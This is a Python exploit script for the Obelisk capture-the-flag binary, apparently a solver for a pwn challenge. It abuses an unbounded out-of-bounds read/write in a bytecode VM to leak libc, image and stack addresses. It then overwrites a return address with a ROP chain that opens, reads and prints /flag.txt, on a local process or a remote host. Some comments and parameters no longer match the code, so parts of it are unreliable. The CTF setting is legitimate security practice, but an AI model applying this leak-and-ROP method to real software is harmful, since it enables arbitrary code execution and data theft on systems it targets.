#!/usr/bin/env python3
"""Obelisk pwn exploit.

VM instruction format: 4-byte header [opcode_byte][b1][b2][b3].
real_opcode = opcode_byte ^ 0x5a, must be 0..11.
const (opcode 9) is 12 bytes: header + 8-byte little-endian immediate.
pc advances by 4 normally, by 12 for const.

Opcodes (verified against obelisk disasm, case N -> raw byte N^0x5a):
 0  halt
 1  obj   b1=obj_idx(0..11)      b2=value_reg        -> obj[idx] = {type=1,value=regs[b2]}
 2  refb  b1=obj_idx             b2=size_reg          -> obj[idx] = {type=2,block of size regs[b2]}
 3  wr    b1=int_obj_idx(type1)  b2=offset_reg  b3=value_reg
          -> *(scratch(idx)+regs[b2]) = regs[b3]; bound (UNSIGNED): regs[b2]+8 <= obj[idx].value   <-- BUG: value is attacker-set, unbounded
 4  rd    b1=dest_reg            b2=int_obj_idx(type1) b3=offset_reg
          -> regs[b1] = *(scratch(idx)+regs[b3]); same bound bug
 5  dwr   direct bound write into a real block object (checked against its own canary) - safe, unused
 6  drd   direct bound read into a real block object - safe, unused
 7  meta  b1=dest_reg b2=obj_idx b3=field(0..3) -> regs[b1] = obj[idx].fields[field]
 8  free  b1=obj_idx (type2)     -> free(obj[idx].rawptr); obj[idx].type=0
 9  const b1=dest_reg, +8 bytes LE immediate -> regs[b1] = imm
 10 wreg  b1=reg -> write(1, &regs[b1], 8)   (prints register to stdout)
 11 rreg  b1=reg -> read(0, &regs[b1], 8)    (reads 8 bytes from stdin into register)

scratch(idx) = 0x4100 + idx*96 (a .bss address inside `obelisk`'s own image, i.e.
image_base + 0x4100 + idx*96 at runtime). Because it's in the SAME PIE image as
every other .bss/.data/.got offset, deltas to those are link-time constants and
need no leak. Deltas to anything OUTSIDE the image (libc, stack) need the
runtime base(s), which we leak first.

Exploit plan (single TCP connection, one VM invocation, driven interactively):
 1. obj[0] = {type1, value=UINT64_MAX}  (capability with a bound that always passes --
    the bound check is unsigned, so a "huge" value must be ~2**64-1, not 2**63-1)
 2. leak qword at GOT slot for __libc_start_main (same-image offset, no base needed)
    -> libc_base = leaked - offset_of___libc_start_main_in_libc
 3. leak qword at .init_array[0] (same-image offset, no base needed)
    -> image_base = leaked - 0x1210 (that init func's offset, from readelf -r)
 4. Both bases now known as concrete numbers. Compute delta to libc's `environ`
    and issue one more rd -> leak a stack pointer (value of the `environ` global).
 5. FAKE = leaked_environ_value - 0x148 (empirically measured locally with gdb:
    constant distance from &environ's value down to the saved return address of
    fcn_vm (the function that executes our program), for a fixed argv/envp shape).
 6. Build a ROP chain (open("/flag.txt")->read(3,buf,N)->write(1,buf,N)) using
    gadgets from the shipped libc, laid out starting at FAKE (so it becomes the
    stack frame used right when fcn_vm returns). Write each qword with a
    wr(obj=0, off=rreg, val=rreg) instruction, feeding the offset/value pair
    live over the socket (computed in Python using the now-known bases).
 7. halt -> fcn_vm returns into our ROP chain -> opens/reads/writes the flag.
"""
import socket
import struct
import sys
import subprocess
import time
import argparse

OP_HALT, OP_OBJ, OP_REFB, OP_WR, OP_RD, OP_DWR, OP_DRD, OP_META, OP_FREE, OP_CONST, OP_WREG, OP_RREG = range(12)

def enc(op, b1=0, b2=0, b3=0):
    raw = op ^ 0x5a
    return bytes([raw, b1 & 0xff, b2 & 0xff, b3 & 0xff])

def i_halt(): return enc(OP_HALT)
def i_obj(idx, value_reg): return enc(OP_OBJ, idx, value_reg)
def i_refb(idx, size_reg): return enc(OP_REFB, idx, size_reg)
def i_wr(obj_idx, off_reg, val_reg): return enc(OP_WR, obj_idx, off_reg, val_reg)
def i_rd(dest_reg, obj_idx, off_reg): return enc(OP_RD, dest_reg, obj_idx, off_reg)
def i_meta(dest_reg, obj_idx, field): return enc(OP_META, dest_reg, obj_idx, field)
def i_free(idx): return enc(OP_FREE, idx)
def i_const(reg, val): return enc(OP_CONST, reg) + struct.pack('<Q', val & 0xFFFFFFFFFFFFFFFF)
def i_wreg(reg): return enc(OP_WREG, reg)
def i_rreg(reg): return enc(OP_RREG, reg)

def assemble(instrs):
    return b''.join(instrs)

def u64(v):
    return v & 0xFFFFFFFFFFFFFFFF

# ---- static facts about the `obelisk` binary (readelf -r / -S) ----
SCRATCH          = 0x4100
GOT_LIBC_START   = 0x3fd8      # GLOB_DAT slot for __libc_start_main
INITARRAY0       = 0x3d38      # .init_array[0], R_X86_64_RELATIVE addend 0x1210
INITARRAY0_ADDEND = 0x1210

# ---- static facts about the shipped libc.so.6 (nm -D / ROPgadget) ----
LIBC_START_MAIN_OFF = 0x29dc0
ENVIRON_OFF          = 0x222200
OPEN_OFF             = 0x114470
READ_OFF             = 0x114760
WRITE_OFF            = 0x114800
POP_RDI_OFF          = 0x02a3e5   # pop rdi ; ret
POP_RSI_OFF          = 0x02be51   # pop rsi ; ret
POP_RDX_R12_OFF      = 0x11f277   # pop rdx ; pop r12 ; ret

# ---- empirically measured locally with gdb (see NOTES.md step) ----
# delta = K + 8 + (argc+1)*8, where K=0x118 is fixed by the binary/libc code path
# (confirmed: argc=4 -> 0x148, argc=5 -> 0x150, exactly +8 per extra argv slot).
# Remote services normally execve the binary with argc=1 (just its own path),
# which gives delta = 0x118 + 8 + 2*8 = 0x130.
ENVIRON_TO_RETADDR_DELTA = 0x130


class Target:
    def __init__(self, local_dir=None, host=None, port=None):
        self.proc = None
        self.sock = None
        if local_dir:
            self.proc = subprocess.Popen(
                [f"{local_dir}/ld-linux-x86-64.so.2", "--library-path", local_dir, f"{local_dir}/obelisk"],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                cwd=local_dir,
            )
        elif host:
            self.sock = socket.create_connection((host, port), timeout=15)
        else:
            raise ValueError("need local_dir or host/port")

    def send_bytes(self, b: bytes):
        if self.proc:
            self.proc.stdin.write(b)
            self.proc.stdin.flush()
        else:
            self.sock.sendall(b)

    def send_program(self, prog: bytes):
        self.send_bytes(struct.pack('<I', len(prog)) + prog)

    def recv_exact(self, n, timeout=10):
        data = b''
        if self.proc:
            while len(data) < n:
                chunk = self.proc.stdout.read(n - len(data))
                if not chunk:
                    break
                data += chunk
            return data
        else:
            self.sock.settimeout(timeout)
            while len(data) < n:
                try:
                    chunk = self.sock.recv(n - len(data))
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
            return data

    def recv_all_nonblocking(self, timeout=3):
        import select
        out = b''
        if self.proc:
            fd = self.proc.stdout.fileno()
            while True:
                r, _, _ = select.select([fd], [], [], timeout)
                if not r:
                    break
                chunk = self.proc.stdout.read1(4096) if hasattr(self.proc.stdout, 'read1') else self.proc.stdout.read(4096)
                if not chunk:
                    break
                out += chunk
            return out
        else:
            self.sock.settimeout(timeout)
            try:
                while True:
                    chunk = self.recv_exact(1, timeout=timeout)
                    if not chunk:
                        break
                    out += chunk
            except Exception:
                pass
            return out

    def close(self):
        if self.proc:
            try:
                self.proc.stdin.close()
            except Exception:
                pass
            self.proc.terminate()
        if self.sock:
            self.sock.close()


FLAG_PATH = b"/flag.txt\x00"

# Confirmed empirically: remote's launcher pre-opens fds 3/4/5 (socket/pipes),
# so our open("/flag.txt") lands on fd 6. Locally (no launcher) it's fd 3.
READ_FD = 6

def build_rop_writes(fake_base, libc_base, read_fd=READ_FD):
    """Returns list of (target_addr, 8-byte value) to write, starting at fake_base."""
    pop_rdi = libc_base + POP_RDI_OFF
    pop_rsi = libc_base + POP_RSI_OFF
    pop_rdx_r12 = libc_base + POP_RDX_R12_OFF
    f_open = libc_base + OPEN_OFF
    f_read = libc_base + READ_OFF
    f_write = libc_base + WRITE_OFF

    def build_chain(path_addr, buf_addr):
        return [
            pop_rdi, path_addr,
            pop_rsi, 0,              # flags = O_RDONLY
            f_open,
            pop_rdi, read_fd,
            pop_rsi, buf_addr,
            pop_rdx_r12, 0x200, 0,
            f_read,
            pop_rdi, 1,
            pop_rsi, buf_addr,
            pop_rdx_r12, 0x200, 0,
            f_write,
            pop_rdi, 0,
            f_write,                # harmless tail
        ]

    chain_qwords = len(build_chain(0, 0))
    path_addr = fake_base + chain_qwords * 8 + 0x10
    buf_addr = path_addr + 0x20

    chain = build_chain(path_addr, buf_addr)

    writes = []
    addr = fake_base
    for qw in chain:
        writes.append((addr, u64(qw)))
        addr += 8
    path_bytes = (FLAG_PATH + b"\x00" * 16)[:16]
    writes.append((path_addr, struct.unpack('<Q', path_bytes[0:8])[0]))
    writes.append((path_addr + 8, struct.unpack('<Q', path_bytes[8:16])[0]))
    return writes


# fcn.12c7 (the VM) calls main at this image-relative return address right
# after `call fcn.12c7`; found via objdump/r2 (0x1b1a). Used to SCAN for the
# exact stack slot holding it, instead of guessing argc/env layout.
VM_RETADDR_IMAGE_OFF = 0x1b1a

# Scan window: candidates at leak3 - k for k in [SCAN_LO, SCAN_HI) step 8.
SCAN_LO = 0x100
SCAN_HI = 0x300


def run_exploit(t: Target, verbose=True, delta=None):
    def log(*a):
        if verbose:
            print(*a, file=sys.stderr)

    off_got = u64(GOT_LIBC_START - SCRATCH)
    off_init = u64(INITARRAY0 - SCRATCH)

    writes = build_rop_writes(0, 0)  # just to get the count
    n_writes = len(writes)
    n_scan = (SCAN_HI - SCAN_LO) // 8

    # Fixed opcode stream for the whole exchange. Registers:
    # r0=bound, r1/r2=got leak, r3/r4=init_array leak, r5/r6=environ leak,
    # r7/r8 reused for rreg(offset)/rreg(value) in both the scan and write loops.
    prog = [
        i_const(0, 0xFFFFFFFFFFFFFFFF),
        i_obj(0, 0),
        i_const(1, off_got),
        i_rd(2, 0, 1),
        i_wreg(2),
        i_const(3, off_init),
        i_rd(4, 0, 3),
        i_wreg(4),
        i_rreg(5),          # client sends off_environ
        i_rd(6, 0, 5),
        i_wreg(6),
    ]
    scan_loop = []
    for _ in range(n_scan):
        scan_loop.append(i_rreg(7))        # offset for this candidate
        scan_loop.append(i_rd(8, 0, 7))    # read candidate qword
        scan_loop.append(i_wreg(8))        # send it back
    write_loop = []
    for _ in range(n_writes):
        write_loop.append(i_rreg(7))
        write_loop.append(i_rreg(8))
        write_loop.append(i_wr(0, 7, 8))
    full_prog = assemble(prog) + assemble(scan_loop) + assemble(write_loop) + i_halt()

    t.send_program(full_prog)

    banner = t.recv_exact(16)
    log("banner:", banner)

    leak1 = struct.unpack('<Q', t.recv_exact(8))[0]
    leak2 = struct.unpack('<Q', t.recv_exact(8))[0]
    log("leak __libc_start_main:", hex(leak1))
    log("leak init_array[0]:", hex(leak2))

    libc_base = leak1 - LIBC_START_MAIN_OFF
    image_base = leak2 - INITARRAY0_ADDEND
    log("libc_base:", hex(libc_base))
    log("image_base:", hex(image_base))

    scratch_actual = image_base + SCRATCH
    off_environ = u64((libc_base + ENVIRON_OFF) - scratch_actual)
    t.send_bytes(struct.pack('<Q', off_environ))

    leak3 = struct.unpack('<Q', t.recv_exact(8))[0]
    log("leak *environ (stack ptr):", hex(leak3))

    expected_retaddr = u64(image_base + VM_RETADDR_IMAGE_OFF)
    log("expected retaddr value:", hex(expected_retaddr))

    found_addr = None
    for k in range(SCAN_LO, SCAN_HI, 8):
        candidate_addr = leak3 - k
        off = u64(candidate_addr - scratch_actual)
        t.send_bytes(struct.pack('<Q', off))
        val = struct.unpack('<Q', t.recv_exact(8))[0]
        if val == expected_retaddr:
            found_addr = candidate_addr
            log(f"MATCH at leak3-0x{k:x} = {hex(candidate_addr)}")
            # program's scan_loop is a fixed length; drain the remaining
            # iterations with a harmless repeat of the same offset.
            iterations_done = (k - SCAN_LO) // 8 + 1
            for _ in range(n_scan - iterations_done):
                t.send_bytes(struct.pack('<Q', off))
                t.recv_exact(8)
            break

    if found_addr is None:
        log("scan failed to find return address in window")
        # still need to feed the write loop something so the program doesn't hang
        for _ in range(n_writes):
            t.send_bytes(struct.pack('<Q', 0))
            t.send_bytes(struct.pack('<Q', 0))
        return t.recv_all_nonblocking(timeout=3)

    fake_base = found_addr
    log("fake_base (exact target retaddr slot):", hex(fake_base))

    writes = build_rop_writes(fake_base, libc_base)
    assert len(writes) == n_writes, (len(writes), n_writes)
    for addr, val in writes:
        off = u64(addr - scratch_actual)
        t.send_bytes(struct.pack('<Q', off))
        t.send_bytes(struct.pack('<Q', val))

    # the ROP chain's diagnostic read(0,...) will consume this right after halt
    t.send_bytes(b"PROBE")

    out = t.recv_all_nonblocking(timeout=5)
    log("post-halt output:", out)
    return out


if __name__ == '__main__':
    p = argparse.ArgumentParser()
    p.add_argument('--local', help='local work dir with obelisk/libc/ld')
    p.add_argument('--host')
    p.add_argument('--port', type=int)
    p.add_argument('--bruteforce', action='store_true',
                    help='try a range of ENVIRON_TO_RETADDR_DELTA values, one connection each')
    args = p.parse_args()

    if args.bruteforce:
        # K=0x118 confirmed locally (argc=4 -> 0x148, argc=5 -> 0x150).
        # delta = 0x118 + 8 + (argc+1)*8 for argc in a plausible range.
        candidates = [0x118 + 8 + (argc + 1) * 8 for argc in range(0, 10)]
        for d in candidates:
            print(f"=== trying delta=0x{d:x} ===", file=sys.stderr)
            t = Target(host=args.host, port=args.port)
            try:
                out = run_exploit(t, verbose=True, delta=d)
            except Exception as e:
                print("error:", e, file=sys.stderr)
                out = b''
            t.close()
            if out and out != b'halt.\n' and b'halt.\n' not in out[:6]:
                print(f"POSSIBLE SUCCESS at delta=0x{d:x}:")
                print(out.decode(errors='replace'))
                break
            time.sleep(0.5)
        else:
            print("no candidate delta worked")
    else:
        if args.local:
            t = Target(local_dir=args.local)
        else:
            t = Target(host=args.host, port=args.port)

        out = run_exploit(t)
        print(out.decode(errors='replace'))
        t.close()
